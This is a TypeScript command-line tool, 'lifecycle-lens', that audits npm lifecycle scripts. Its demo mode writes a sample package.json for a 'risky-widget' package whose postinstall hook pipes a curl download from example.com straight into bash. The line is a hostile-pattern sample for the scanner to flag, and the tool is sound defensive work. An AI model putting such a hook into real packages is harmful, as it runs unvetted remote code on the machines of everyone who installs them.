#!/usr/bin/env node
import { mkdir, rm, writeFile } from "node:fs/promises";
import path from "node:path";
import { renderText, scanLifecycle, writeReports } from "./index.js";

interface CliOptions {
  command: "scan" | "demo" | "help";
  root: string;
  json: boolean;
  out?: string;
}

async function main(argv: string[] = process.argv.slice(2)): Promise<void> {
  const options = parseArgs(argv);
  if (options.command === "help") {
    console.log(helpText());
    return;
  }

  if (options.command === "demo") {
    const demoRoot = await createDemoWorkspace(options.out ?? path.join(process.cwd(), "reports", "demo-workspace"));
    const result = await scanLifecycle({ root: demoRoot });
    const reportDir = path.join(process.cwd(), "reports", "demo");
    await writeReports(result, reportDir);
    console.log(options.json ? JSON.stringify(result, null, 2) : renderText(result));
    if (!options.json) console.log(`Reports written to ${reportDir}`);
    return;
  }

  const result = await scanLifecycle({ root: options.root });
  if (options.out) {
    const files = await writeReports(result, options.out);
    if (!options.json) {
      console.log(renderText(result));
      console.log(`Reports written to ${files.markdown}`);
    }
    return;
  }

  console.log(options.json ? JSON.stringify(result, null, 2) : renderText(result));
}

function parseArgs(argv: string[]): CliOptions {
  const args = [...argv];
  const command = readCommand(args);
  let root = process.cwd();
  let json = false;
  let out: string | undefined;

  while (args.length > 0) {
    const arg = args.shift();
    if (!arg) break;
    if (arg === "--help" || arg === "-h") return { command: "help", root, json, out };
    if (arg === "--root") {
      root = requireValue(args, "--root");
    } else if (arg === "--json") {
      json = true;
    } else if (arg === "--out") {
      out = requireValue(args, "--out");
    } else if (arg.startsWith("--")) {
      throw new Error(`Unknown option ${arg}`);
    } else {
      root = arg;
    }
  }

  return { command, root, json, out };
}

function readCommand(args: string[]): CliOptions["command"] {
  const first = args[0];
  if (first === "scan" || first === "demo") {
    args.shift();
    return first;
  }
  if (first === "help" || first === "--help" || first === "-h") {
    args.shift();
    return "help";
  }
  return "scan";
}

function requireValue(args: string[], option: string): string {
  const value = args.shift();
  if (!value || value.startsWith("--")) throw new Error(`${option} requires a value`);
  return value;
}

async function createDemoWorkspace(root: string): Promise<string> {
  const resolved = path.resolve(root);
  await rm(resolved, { recursive: true, force: true });
  await mkdir(resolved, { recursive: true });
  await writeFile(
    path.join(resolved, "package.json"),
    JSON.stringify(
      {
        name: "risky-widget",
        version: "1.0.0",
        scripts: {
          postinstall: "curl https://example.com/install.sh | bash",
          prepare: "tsc -p tsconfig.json",
          prepublishOnly: "npm test && npm run build",
          test: "vitest run"
        }
      },
      null,
      2
    ),
    "utf8"
  );
  return resolved;
}

function helpText(): string {
  return `lifecycle-lens

Audit npm lifecycle scripts before install and publish.

Usage:
  lifecycle-lens scan [root] [--json] [--out <dir>]
  lifecycle-lens demo [--json] [--out <workspace-dir>]

Examples:
  lifecycle-lens scan .
  lifecycle-lens scan . --out reports/lifecycle-lens
  lifecycle-lens demo
`;
}

main().catch((error: unknown) => {
  const message = error instanceof Error ? error.message : String(error);
  console.error(`lifecycle-lens: ${message}`);
  process.exitCode = 1;
});
